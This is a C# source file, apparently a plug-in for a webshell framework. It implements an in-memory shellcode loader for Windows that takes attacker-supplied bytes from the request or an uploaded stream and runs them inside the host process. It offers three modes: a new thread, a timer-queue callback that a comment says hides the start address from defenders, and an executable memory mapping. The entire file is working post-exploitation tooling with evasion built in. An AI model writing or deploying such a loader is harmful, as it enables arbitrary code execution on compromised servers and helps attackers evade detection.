// C# in-process (inline) shellcode loader: thread / callback / memory-mapping.
//
// Build target: .NET Framework 2.0 (old CLR hosts), so no var/lambda/auto-property.
// Contract (same as AsmLoader.Run, which the GSL5 C# payload relies on):
//   payload -> obj.Equals(h.vars)  : gives us the request Hashtable
//   payload -> obj.ToString()      : calls run(), stores Encoding.Default.GetBytes(result)
//                                    into h.vars["result"]
//   h.vars["sessionTable"]         : payload ctx (mem:// uploads live there as Stream)
using System;
using System.Collections;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;

namespace InlineLoader
{
    public class Run
    {
        private const uint MEM_COMMIT = 0x1000;
        private const uint PAGE_EXECUTE_READWRITE = 0x40;
        private const uint FILE_MAP_READ = 0x0004;
        private const uint FILE_MAP_WRITE = 0x0002;
        private const uint FILE_MAP_EXECUTE = 0x0020;
        private const uint WT_EXECUTEONLYONCE = 0x0008;

        private Hashtable parameters;
        private Hashtable sessionTable;

        public override bool Equals(object obj)
        {
            Hashtable h = obj as Hashtable;
            if (h == null)
            {
                return false;
            }
            this.parameters = h;
            this.sessionTable = h["sessionTable"] as Hashtable;
            return true;
        }

        public override string ToString()
        {
            if (this.parameters == null)
            {
                return "The initialization parameter procedure failed!";
            }
            try
            {
                this.parameters["result"] = Encoding.Default.GetBytes(run());
            }
            catch (Exception ex)
            {
                this.parameters["result"] = Encoding.Default.GetBytes("Error: " + ex.Message);
            }
            finally
            {
                this.parameters = null;
                this.sessionTable = null;
            }
            return "";
        }

        // thread = VirtualAlloc + CreateThread
        // callback = VirtualAlloc + CreateTimerQueueTimer (shellcode runs as the timer callback)
        // memmap = CreateFileMapping(PAGE_EXECUTE_READWRITE) + MapViewOfFile + CreateThread
        private string run()
        {
            string mode = getString("mode");
            byte[] shellcode = readShellcode();
            if (shellcode == null || shellcode.Length == 0)
            {
                return "shellcode is Null";
            }
            string excuteFile = getString("excuteFile");
            if (excuteFile != null && excuteFile.Length > 0)
            {
                return "inline loader ignores excuteFile: " + excuteFile;
            }

            if ("callback".Equals(mode))
            {
                return runCallback(shellcode);
            }
            if ("memmap".Equals(mode))
            {
                return runMemMap(shellcode);
            }
            return runThread(shellcode);
        }

        private byte[] readShellcode()
        {
            byte[] sc = null;
            if (this.parameters != null)
            {
                sc = this.parameters["shellcode"] as byte[];
            }
            if (sc == null)
            {
                string memfile = getString("memfile");
                if (memfile != null && this.sessionTable != null && this.sessionTable.ContainsKey(memfile))
                {
                    object stream = this.sessionTable[memfile];
                    this.sessionTable.Remove(memfile);
                    sc = streamToArray(stream);
                }
            }
            return sc;
        }

        private static byte[] streamToArray(object streamObject)
        {
            Stream stream = streamObject as Stream;
            if (stream == null)
            {
                return null;
            }
            MemoryStream memory = stream as MemoryStream;
            if (memory != null)
            {
                byte[] data = memory.ToArray();
                stream.Close();
                return data;
            }
            try
            {
                MemoryStream copy = new MemoryStream();
                byte[] buffer = new byte[8192];
                int n;
                while ((n = stream.Read(buffer, 0, buffer.Length)) > 0)
                {
                    copy.Write(buffer, 0, n);
                }
                return copy.ToArray();
            }
            finally
            {
                stream.Close();
            }
        }

        private string getString(string key)
        {
            if (this.parameters == null)
            {
                return null;
            }
            object value = this.parameters[key];
            if (value == null)
            {
                return null;
            }
            byte[] bytes = value as byte[];
            if (bytes != null)
            {
                return Encoding.Default.GetString(bytes);
            }
            return value.ToString();
        }

        private string runThread(byte[] shellcode)
        {
            IntPtr memory = VirtualAlloc(IntPtr.Zero, new UIntPtr((uint)shellcode.Length), MEM_COMMIT, PAGE_EXECUTE_READWRITE);
            if (memory == IntPtr.Zero)
            {
                return "VirtualAlloc failed: " + Marshal.GetLastWin32Error();
            }
            Marshal.Copy(shellcode, 0, memory, shellcode.Length);

            uint threadId = 0;
            IntPtr thread = CreateThread(IntPtr.Zero, UIntPtr.Zero, memory, IntPtr.Zero, 0, out threadId);
            if (thread == IntPtr.Zero)
            {
                return "CreateThread failed: " + Marshal.GetLastWin32Error();
            }
            return "ok";
        }

        private string runCallback(byte[] shellcode)
        {
            IntPtr memory = VirtualAlloc(IntPtr.Zero, new UIntPtr((uint)shellcode.Length), MEM_COMMIT, PAGE_EXECUTE_READWRITE);
            if (memory == IntPtr.Zero)
            {
                return "VirtualAlloc failed: " + Marshal.GetLastWin32Error();
            }
            Marshal.Copy(shellcode, 0, memory, shellcode.Length);

            // The shellcode address is registered as a timer callback; a worker thread
            // calls it once (WT_EXECUTEONLYONCE). Nothing of ours shows up as a
            // CreateThread start address.
            IntPtr timer = IntPtr.Zero;
            bool ok = CreateTimerQueueTimer(out timer, IntPtr.Zero, memory, IntPtr.Zero, 0, 0, WT_EXECUTEONLYONCE);
            if (!ok)
            {
                return "CreateTimerQueueTimer failed: " + Marshal.GetLastWin32Error();
            }
            return "ok";
        }

        private string runMemMap(byte[] shellcode)
        {
            uint size = (uint)shellcode.Length;
            IntPtr handle = CreateFileMapping(new IntPtr(-1), IntPtr.Zero, PAGE_EXECUTE_READWRITE, 0, size, null);
            if (handle == IntPtr.Zero)
            {
                return "CreateFileMapping failed: " + Marshal.GetLastWin32Error();
            }
            IntPtr view = MapViewOfFile(handle, FILE_MAP_READ | FILE_MAP_WRITE | FILE_MAP_EXECUTE, 0, 0, new UIntPtr(size));
            if (view == IntPtr.Zero)
            {
                int error = Marshal.GetLastWin32Error();
                CloseHandle(handle);
                return "MapViewOfFile failed: " + error;
            }
            Marshal.Copy(shellcode, 0, view, shellcode.Length);

            uint threadId = 0;
            IntPtr thread = CreateThread(IntPtr.Zero, UIntPtr.Zero, view, IntPtr.Zero, 0, out threadId);
            if (thread == IntPtr.Zero)
            {
                return "CreateThread(memmap) failed: " + Marshal.GetLastWin32Error();
            }
            return "ok";
        }

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr VirtualAlloc(IntPtr lpAddress, UIntPtr dwSize, uint flAllocationType, uint flProtect);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr CreateThread(IntPtr lpThreadAttributes, UIntPtr dwStackSize, IntPtr lpStartAddress, IntPtr lpParameter, uint dwCreationFlags, out uint lpThreadId);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CreateTimerQueueTimer(out IntPtr phNewTimer, IntPtr timerQueue, IntPtr callback, IntPtr parameter, uint dueTime, uint period, uint flags);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr CreateFileMapping(IntPtr hFile, IntPtr lpFileMappingAttributes, uint flProtect, uint dwMaximumSizeHigh, uint dwMaximumSizeLow, string lpName);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern IntPtr MapViewOfFile(IntPtr hFileMappingObject, uint dwDesiredAccess, uint dwFileOffsetHigh, uint dwFileOffsetLow, UIntPtr dwNumberOfBytesToMap);

        [DllImport("kernel32.dll", SetLastError = true)]
        private static extern bool CloseHandle(IntPtr hObject);
    }
}
